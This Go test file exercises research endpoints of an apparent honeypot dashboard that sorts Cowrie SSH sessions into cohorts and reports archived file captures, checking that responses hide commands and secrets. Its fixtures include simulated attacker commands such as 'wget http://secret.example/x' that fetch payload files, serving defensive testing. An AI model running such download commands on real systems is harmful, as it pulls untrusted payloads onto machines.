package web

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/networkshard/shardlure/internal/store"
	"github.com/networkshard/shardlure/pkg/models"
)

func researchWebEvent(t *testing.T, s *Server, ts time.Time, kind models.EventKind, session, command, filename, password string) int64 {
	t.Helper()
	e := &models.Event{
		TS:        ts,
		Source:    models.SourceCowrie,
		Kind:      kind,
		SrcIP:     "203.0.113.77",
		SessionID: session,
		ActorID:   "cowrie:web-research",
		Command:   command,
		Filename:  filename,
		Password:  password,
	}
	if err := s.st.InsertEvent(e); err != nil {
		t.Fatal(err)
	}
	return e.ID
}

func decodeResearch(t *testing.T, recorder *httptest.ResponseRecorder) researchResponse {
	t.Helper()
	var resp researchResponse
	if err := json.Unmarshal(recorder.Body.Bytes(), &resp); err != nil {
		t.Fatalf("decode research response: %v body=%s", err, recorder.Body.String())
	}
	return resp
}

func findResearchTable(t *testing.T, resp researchResponse, titlePart string) researchTable {
	t.Helper()
	for _, table := range resp.Tables {
		if strings.Contains(table.Title, titlePart) {
			return table
		}
	}
	t.Fatalf("no table titled %q in %+v", titlePart, resp.Tables)
	return researchTable{}
}

func TestResearchOutcomesHandlerCohortsAndSessionLinks(t *testing.T) {
	s := newIntelTestServer(t, nil)
	now := time.Now().UTC()

	researchWebEvent(t, s, now.Add(-time.Hour), models.KindConnect, "web-commands", "", "", "")
	researchWebEvent(t, s, now.Add(-59*time.Minute), models.KindCommand, "web-commands", "preaccept-secret", "", "")
	researchWebEvent(t, s, now.Add(-58*time.Minute), models.KindAccepted, "web-commands", "", "", "")
	researchWebEvent(t, s, now.Add(-57*time.Minute), models.KindCommand, "web-commands", "post-secret", "", "")
	researchWebEvent(t, s, now.Add(-2*time.Hour), models.KindConnect, "web-noauth", "", "", "")
	researchWebEvent(t, s, now.Add(-3*time.Hour), models.KindConnect, "web-rejected", "", "", "")
	researchWebEvent(t, s, now.Add(-179*time.Minute), models.KindFailedPass, "web-rejected", "", "", "not-part-of-research")

	rec := httptest.NewRecorder()
	s.handleResearchOutcomes(rec, httptest.NewRequest(http.MethodGet, "/api/intel/research/outcomes", nil))
	if rec.Code != http.StatusOK {
		t.Fatalf("code = %d body=%s", rec.Code, rec.Body.String())
	}
	if got := rec.Header().Get("Cache-Control"); got != "no-store" {
		t.Fatalf("cache-control = %q, want no-store", got)
	}
	resp := decodeResearch(t, rec)
	if !strings.Contains(resp.Note, "disjoint") || !strings.Contains(resp.Note, "incomplete") {
		t.Fatalf("note does not explain the contract: %q", resp.Note)
	}
	for _, secret := range []string{"preaccept-secret", "post-secret", "not-part-of-research"} {
		if strings.Contains(rec.Body.String(), secret) {
			t.Fatalf("response leaked command text %q", secret)
		}
	}

	summary := findResearchTable(t, resp, "Settled outcome cohorts")
	if len(summary.Rows) != 7 {
		t.Fatalf("summary rows = %d, want 7: %+v", len(summary.Rows), summary.Rows)
	}
	want := map[string]string{
		"connected, no authentication observed":               "1",
		"authentication attempted, no accepted login":         "1",
		"accepted, no command, tunnel or file event recorded": "0",
		"accepted, tunnel only":                               "0",
		"accepted, commands only":                             "1",
		"accepted, file events only":                          "0",
		"accepted, mixed action":                              "0",
	}
	for _, row := range summary.Rows {
		if label, ok := want[row.Cells[0]]; ok && row.Cells[1] != label {
			t.Fatalf("%s sessions = %s, want %s", row.Cells[0], row.Cells[1], label)
		}
	}

	cohort := findResearchTable(t, resp, "Cohort sessions")
	if len(cohort.Rows) != 3 {
		t.Fatalf("cohort rows = %d, want 3: %+v", len(cohort.Rows), cohort.Rows)
	}
	seen := map[string]bool{}
	for _, row := range cohort.Rows {
		if row.Session == "" || row.Session != row.Cells[0] {
			t.Fatalf("cohort row lacks a session link: %+v", row)
		}
		seen[row.Session] = true
	}
	if !seen["web-commands"] || !seen["web-noauth"] || !seen["web-rejected"] {
		t.Fatalf("cohort sessions = %#v", seen)
	}

	contrib := findResearchTable(t, resp, "Recent post-login contributions")
	if len(contrib.Rows) == 0 {
		t.Fatal("expected post-login contribution rows")
	}
	for _, row := range contrib.Rows {
		if row.Session == "" || row.Cells[1] != row.Session {
			t.Fatalf("contribution row lacks a session link: %+v", row)
		}
		if row.Cells[0] == "" || row.Cells[0] == "0" {
			t.Fatalf("contribution row lacks an exact event id: %+v", row)
		}
	}
}

func TestResearchArchiveHandlerRepeatFailuresAndNoJob(t *testing.T) {
	s := newIntelTestServer(t, nil)
	now := time.Now().UTC()
	const sameHash = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb"

	researchWebEvent(t, s, now.Add(-30*time.Minute), models.KindConnect, "archive-session", "", "", "")
	researchWebEvent(t, s, now.Add(-29*time.Minute), models.KindAccepted, "archive-session", "", "", "")
	first := researchWebEvent(t, s, now.Add(-20*time.Minute), models.KindFileDown, "archive-session", "wget http://secret.example/x", "payload.bin", "hunter2")
	second := researchWebEvent(t, s, now.Add(-19*time.Minute), models.KindFileDown, "archive-session", "wget http://secret.example/y", "second.bin", "")
	failed := researchWebEvent(t, s, now.Add(-18*time.Minute), models.KindFileDown, "archive-session", "wget http://secret.example/fail", "failed.bin", "")
	researchWebEvent(t, s, now.Add(-17*time.Minute), models.KindFileDown, "other-session", "wget http://secret.example/z", "other.bin", "")

	ctx := context.Background()
	if _, err := s.st.DiscoverFileCaptures(ctx, 100); err != nil {
		t.Fatal(err)
	}
	jobs, err := s.st.ClaimFileCaptures(ctx, now, 10, time.Minute)
	if err != nil {
		t.Fatal(err)
	}
	byEvent := make(map[int64]store.FileCaptureJob, len(jobs))
	for _, job := range jobs {
		byEvent[job.EventID] = job
	}
	for _, id := range []int64{first, second} {
		job, ok := byEvent[id]
		if !ok {
			t.Fatalf("event %d has no claimed job", id)
		}
		if err := s.st.CompleteFileCapture(ctx, job, now.Add(time.Second), store.FileCaptureResult{
			Status: store.FileCaptureArchived, LocalPath: "/inert/evidence/result", SHA256: sameHash, SizeBytes: 128,
		}); err != nil {
			t.Fatalf("archive event %d: %v", id, err)
		}
	}
	job, ok := byEvent[failed]
	if !ok {
		t.Fatalf("failed event has no claimed job")
	}
	if err := s.st.CompleteFileCapture(ctx, job, now.Add(time.Second), store.FileCaptureResult{
		Status: store.FileCaptureFailed, Reason: store.FileCaptureWriteFailure,
	}); err != nil {
		t.Fatalf("fail event: %v", err)
	}
	researchWebEvent(t, s, now.Add(-16*time.Minute), models.KindFileDown, "archive-session", "wget http://secret.example/nojob", "nojob.bin", "")

	rec := httptest.NewRecorder()
	req := httptest.NewRequest(http.MethodGet, "/api/intel/research/archive?id=archive-session", nil)
	s.handleResearchArchive(rec, req)
	if rec.Code != http.StatusOK {
		t.Fatalf("code = %d body=%s", rec.Code, rec.Body.String())
	}
	if got := rec.Header().Get("Cache-Control"); got != "no-store" {
		t.Fatalf("cache-control = %q, want no-store", got)
	}
	resp := decodeResearch(t, rec)
	if !strings.Contains(resp.Note, "disk-integrity") || !strings.Contains(resp.Note, "does not prove") {
		t.Fatalf("note must keep the archive claim bounded: %q", resp.Note)
	}
	for _, secret := range []string{"secret.example", "payload.bin", "second.bin", "sshd", "hunter2", "nojob.bin"} {
		if strings.Contains(rec.Body.String(), secret) {
			t.Fatalf("archive response leaked %q: %s", secret, rec.Body.String())
		}
	}

	result := findResearchTable(t, resp, "Session archive result")
	if len(result.Rows) != 1 {
		t.Fatalf("result rows = %d", len(result.Rows))
	}
	if got := result.Rows[0].Cells; len(got) != 3 || got[0] != "4" || got[1] != "2" || got[2] != "1" {
		t.Fatalf("archive result = %#v, want 4 transfers / 2 archived / 1 distinct", got)
	}

	transfers := findResearchTable(t, resp, "File events")
	if len(transfers.Rows) != 4 {
		t.Fatalf("transfer rows = %d, want 4: %+v", len(transfers.Rows), transfers.Rows)
	}
	states := map[string]string{}
	for _, row := range transfers.Rows {
		states[row.Cells[4]] = row.Cells[5]
	}
	if reason, ok := states["archived"]; !ok || reason != "" {
		t.Fatalf("archived state missing or carried a reason: %#v", states)
	}
	if states["failed"] != store.FileCaptureWriteFailure {
		t.Fatalf("failed reason = %q, want %q", states["failed"], store.FileCaptureWriteFailure)
	}
	if _, ok := states["no job"]; !ok {
		t.Fatalf("no-job transfer not disclosed as its own state: %#v", states)
	}

	again := httptest.NewRecorder()
	s.handleResearchArchive(again, httptest.NewRequest(http.MethodGet, "/api/intel/research/archive?id=archive-session", nil))
	if again.Code != http.StatusOK {
		t.Fatalf("repeat code = %d", again.Code)
	}
	if rec.Body.String() != again.Body.String() {
		t.Fatalf("repeated archive differs:\nfirst  %s\nsecond %s", rec.Body.String(), again.Body.String())
	}

	missing := httptest.NewRecorder()
	s.handleResearchArchive(missing, httptest.NewRequest(http.MethodGet, "/api/intel/research/archive", nil))
	if missing.Code != http.StatusBadRequest {
		t.Fatalf("missing id code = %d, want 400", missing.Code)
	}
}
